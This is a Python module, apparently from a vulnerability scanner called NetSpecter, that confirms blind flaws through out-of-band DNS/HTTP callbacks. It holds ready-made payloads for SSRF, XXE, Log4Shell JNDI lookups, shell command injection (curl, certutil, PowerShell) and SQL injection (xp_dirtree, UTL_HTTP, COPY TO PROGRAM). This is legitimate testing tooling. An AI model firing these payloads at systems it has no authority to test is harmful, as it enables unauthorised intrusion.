"""
NetSpecter Out-of-Band (OOB) Vulnerability Engine & Attack Correlator.
Manages Interactsh cloud listeners and local callback listeners.
Generates specialized blind payloads (SSRF, XXE, Log4j, RCE, OOB-SQLi),
tracks correlation tokens, and verifies blind vulnerabilities via asynchronous callback analysis.
"""

from __future__ import annotations

import asyncio
import logging
import secrets
import string

from netspecter.core.models import WebFinding
from netspecter.oob.interactsh_client import DEFAULT_INTERACTSH_SERVERS, InteractshClient
from netspecter.oob.local_listener import LocalOobListener
from netspecter.oob.models import (
    OobFinding,
    OobInteraction,
    OobPayloadProfile,
    OobSession,
)

logger = logging.getLogger("netspecter.oob.engine")


class AsyncOobEngine:
    """
    Unified Out-of-Band (OOB) Vulnerability Engine.
    Coordinates remote Interactsh cryptographic listeners and embedded local listeners.
    Proves blind vulnerability execution with high confidence and zero false-positives.
    """

    def __init__(
        self,
        mode: str = "remote",  # "remote" (Interactsh) or "local" (LocalOobListener)
        interactsh_server: str | None = None,
        local_http_port: int = 8888,
        local_dns_port: int = 5353,
        poll_interval: float = 3.0,
    ) -> None:
        self.mode = mode.lower()
        self.interactsh_server = interactsh_server or DEFAULT_INTERACTSH_SERVERS[0]
        self.local_http_port = local_http_port
        self.local_dns_port = local_dns_port
        self.poll_interval = poll_interval

        # Underlying listeners
        self._interactsh: InteractshClient | None = None
        self._local_listener: LocalOobListener | None = None

        # State management
        self.session: OobSession | None = None
        self._registered_probes: dict[str, OobPayloadProfile] = {}  # token -> profile
        self._captured_interactions: list[OobInteraction] = []
        self._confirmed_findings: list[OobFinding] = []

        # Background worker
        self._running = False
        self._poller_task: asyncio.Task[None] | None = None

    @property
    def is_running(self) -> bool:
        return self._running

    async def start(self) -> OobSession:
        """Initializes listener session and starts background polling / correlation."""
        if self.mode == "remote":
            try:
                self._interactsh = InteractshClient(server_url=self.interactsh_server)
                self.session = await self._interactsh.register()
            except Exception as e:
                logger.warning(
                    "interactsh_registration_failed_fallback_to_local server=%s error=%s",
                    self.interactsh_server,
                    e,
                )
                self.mode = "local"

        if self.mode == "local":
            self._local_listener = LocalOobListener(
                http_port=self.local_http_port,
                dns_port=self.local_dns_port,
            )
            self.session = await self._local_listener.start()

        if not self.session:
            raise RuntimeError("Failed to initialize OOB session in either remote or local mode.")

        self._running = True
        self._poller_task = asyncio.create_task(self._background_poller(), name="oob_poller")
        logger.info(
            "oob_engine_started mode=%s domain=%s server=%s",
            self.mode,
            self.session.domain,
            self.session.server_url,
        )
        return self.session

    def generate_token(self, prefix: str = "oob") -> str:
        """Generates a random unique alphanumeric correlation token."""
        clean_prefix = "".join(
            c for c in prefix.lower() if c in string.ascii_lowercase or c in string.digits
        )[:6]
        rand_part = secrets.token_hex(4)  # 8 chars
        return f"{clean_prefix}{rand_part}"

    def get_callback_host(self, token: str) -> str:
        """Returns target FQDN for DNS/HTTP callback: {token}.{domain}."""
        if not self.session:
            raise RuntimeError("OOB Engine is not started.")
        return f"{token}.{self.session.domain}"

    def get_callback_url(self, token: str, path: str = "") -> str:
        """Returns full HTTP callback URL."""
        if not self.session:
            raise RuntimeError("OOB Engine is not started.")
        sub_path = f"/{path.lstrip('/')}" if path else f"/{token}"

        if self.session.is_local:
            return f"{self.session.server_url}{sub_path}"
        return f"http://{token}.{self.session.domain}{sub_path}"

    def generate_payloads(
        self,
        vuln_type: str,
        token: str,
    ) -> list[str]:
        """
        Generates protocol-specialized blind vulnerability verification payloads.
        Supported types:
        - blind_ssrf
        - blind_xxe
        - blind_rce
        - log4shell
        - blind_sqli
        """
        host = self.get_callback_host(token)
        url = self.get_callback_url(token)
        vtype = vuln_type.lower()

        if vtype == "blind_ssrf":
            return [
                url,
                f"http://{host}",
                f"https://{host}",
                f"http://{host}:80/{token}",
                f"//127.0.0.1@{host}",
                f"dict://{host}:11211/",
                f"gopher://{host}:70/_",
            ]

        elif vtype == "blind_xxe":
            return [
                f'<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM "{url}"> ]><foo>&xxe;</foo>',
                f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "http://{host}/xxe.dtd">%ext;]><root>test</root>',
                f'<!DOCTYPE test [ <!ENTITY % dtd SYSTEM "{url}"> %dtd; ]>',
            ]

        elif vtype == "log4shell":
            return [
                f"${{jndi:ldap://{host}/a}}",
                f"${{jndi:dns://{host}/a}}",
                f"${{jndi:rmi://{host}/a}}",
                f"${{${{lower:j}}ndi:ldap://{host}/a}}",
                f"${{${{env:NaN:-j}}ndi:ldap://{host}/a}}",
            ]

        elif vtype == "blind_rce":
            return [
                f"$(curl -s {url})",
                f"`curl -s {url}`",
                f"; curl -s {url};",
                f"| nslookup {host}",
                f"& ping -c 2 {host} &",
                f"; ping -c 2 {host};",
                f"|| certutil -urlcache -split -f {url} nul ||",
                f"powershell -c \"Invoke-WebRequest -Uri '{url}'\"",
            ]

        elif vtype == "blind_sqli":
            return [
                # Oracle
                f"' UNION SELECT UTL_INADDR.GET_HOST_ADDRESS('{host}') FROM DUAL--",
                f"'; SELECT UTL_HTTP.REQUEST('{url}') FROM DUAL;--",
                # MSSQL
                f"'; EXEC master..xp_dirtree '\\\\{host}\\share';--",
                f"'; EXEC master..xp_fileexist '\\\\{host}\\share';--",
                # MySQL
                f"' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\', '{host}', '\\\\a'))--",
                # PostgreSQL
                f"'; COPY (SELECT '') to PROGRAM 'curl -s {url}';--",
            ]

        return [url, host]

    def register_probe(
        self,
        token: str,
        vuln_type: str,
        endpoint: str,
        parameter_name: str,
        payload_string: str,
    ) -> OobPayloadProfile:
        """Registers an active probe so incoming callbacks can be attributed to the exact parameter."""
        profile = OobPayloadProfile(
            token=token,
            vuln_type=vuln_type,
            target_endpoint=endpoint,
            parameter_name=parameter_name,
            payload_string=payload_string,
        )
        self._registered_probes[token] = profile
        return profile

    async def wait_for_interaction(
        self,
        token: str,
        timeout: float = 10.0,
    ) -> OobFinding | None:
        """
        Polls until an interaction matching `token` is received or timeout expires.
        Returns verified OobFinding if observed.
        """
        deadline = asyncio.get_running_loop().time() + timeout
        while asyncio.get_running_loop().time() < deadline:
            # Check already confirmed findings
            for f in self._confirmed_findings:
                if f.token == token:
                    return f

            # Check matching interactions
            profile = self._registered_probes.get(token)
            if profile and profile.confirmed and profile.matching_interactions:
                finding = OobFinding(
                    vuln_type=profile.vuln_type,
                    target_endpoint=profile.target_endpoint,
                    parameter_name=profile.parameter_name,
                    token=token,
                    payload_used=profile.payload_string,
                    interaction=profile.matching_interactions[0],
                )
                self._confirmed_findings.append(finding)
                return finding

            await asyncio.sleep(0.5)

        return None

    def get_confirmed_findings(self) -> list[OobFinding]:
        """Returns all confirmed OOB findings."""
        return list(self._confirmed_findings)

    def to_web_findings(self) -> list[WebFinding]:
        """Converts confirmed OOB findings to standard NetSpecter WebFindings."""
        return [f.to_web_finding() for f in self._confirmed_findings]

    async def _background_poller(self) -> None:
        """Continuously polls remote Interactsh or local listener queue and matches tokens."""
        while self._running:
            try:
                new_interactions: list[OobInteraction] = []

                if self._interactsh:
                    new_interactions = await self._interactsh.poll()
                elif self._local_listener:
                    while True:
                        item = await self._local_listener.get_next_interaction(timeout=0.1)
                        if item:
                            new_interactions.append(item)
                        else:
                            break

                for inter in new_interactions:
                    self._process_interaction(inter)

            except Exception as e:
                logger.debug("oob_poller_exception error=%s", e)

            await asyncio.sleep(self.poll_interval)

    def _process_interaction(self, interaction: OobInteraction) -> None:
        """Correlates interaction against registered probes."""
        self._captured_interactions.append(interaction)
        matched_token = None

        # Check direct token match
        if interaction.token in self._registered_probes:
            matched_token = interaction.token
        else:
            # Check if token is embedded in query string or URL
            for token in self._registered_probes:
                if token.lower() in interaction.query.lower():
                    matched_token = token
                    break

        if matched_token:
            profile = self._registered_probes[matched_token]
            profile.confirmed = True
            profile.matching_interactions.append(interaction)

            # Create confirmed finding if not already present
            existing = any(f.token == matched_token for f in self._confirmed_findings)
            if not existing:
                finding = OobFinding(
                    vuln_type=profile.vuln_type,
                    target_endpoint=profile.target_endpoint,
                    parameter_name=profile.parameter_name,
                    token=matched_token,
                    payload_used=profile.payload_string,
                    interaction=interaction,
                )
                self._confirmed_findings.append(finding)
                logger.warning(
                    "oob_vulnerability_confirmed type=%s endpoint=%s param=%s ip=%s proto=%s",
                    profile.vuln_type,
                    profile.target_endpoint,
                    profile.parameter_name,
                    interaction.client_ip,
                    interaction.protocol,
                )

    async def stop(self) -> None:
        """Shuts down background polling tasks and listeners."""
        self._running = False
        if self._poller_task:
            self._poller_task.cancel()
            try:
                await self._poller_task
            except asyncio.CancelledError:
                pass
            self._poller_task = None

        if self._interactsh:
            await self._interactsh.deregister()
            await self._interactsh.aclose()
            self._interactsh = None

        if self._local_listener:
            await self._local_listener.stop()
            self._local_listener = None

        logger.info("oob_engine_stopped")
